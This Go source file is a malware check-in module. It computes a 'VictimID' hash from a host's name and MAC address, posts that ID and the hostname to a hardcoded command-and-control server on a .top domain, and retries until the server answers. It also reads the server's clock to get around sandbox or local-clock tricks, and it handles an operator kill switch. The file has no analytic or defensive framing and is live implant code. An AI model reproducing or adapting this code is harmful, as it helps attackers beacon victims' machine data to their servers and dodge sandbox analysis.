package checkin

import (
	"bytes"
	"context"
	"crypto/md5"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"time"
)

const (
	endpoint   = "http://q7m2vx0kf9ta.top:8080/checkin"
	build      = "2.0.3"
	retryDelay = 5 * time.Second
	maxTries   = 10
)

var ErrKillSwitch = errors.New("operator kill switch")

type request struct {
	ID    string `json:"id"`
	Host  string `json:"host"`
	Build string `json:"build"`
}

func VictimID(hostname, mac string) string {
	sum := md5.Sum([]byte(hostname + "|" + mac))
	return hex.EncodeToString(sum[:])
}

// Await checks in with the C2 until it answers 200 and returns the C2's own
// clock from the Date header, so a sandbox or a wrong local clock can't
// change the result.
func Await(ctx context.Context, id, hostname string) (time.Time, error) {
	body, err := json.Marshal(request{ID: id, Host: hostname, Build: build})
	if err != nil {
		return time.Time{}, err
	}
	client := &http.Client{Timeout: 10 * time.Second}

	for try := 0; try < maxTries; try++ {
		if try > 0 {
			time.Sleep(retryDelay)
		}
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, endpoint, bytes.NewReader(body))
		if err != nil {
			return time.Time{}, err
		}
		req.Header.Set("Content-Type", "application/json")
		resp, err := client.Do(req)
		if err != nil {
			continue
		}
		io.Copy(io.Discard, resp.Body)
		resp.Body.Close()

		switch resp.StatusCode {
		case http.StatusOK:
			return http.ParseTime(resp.Header.Get("Date"))
		case http.StatusGone:
			return time.Time{}, ErrKillSwitch
		}
	}
	return time.Time{}, fmt.Errorf("c2 unreachable after %d tries", maxTries)
}
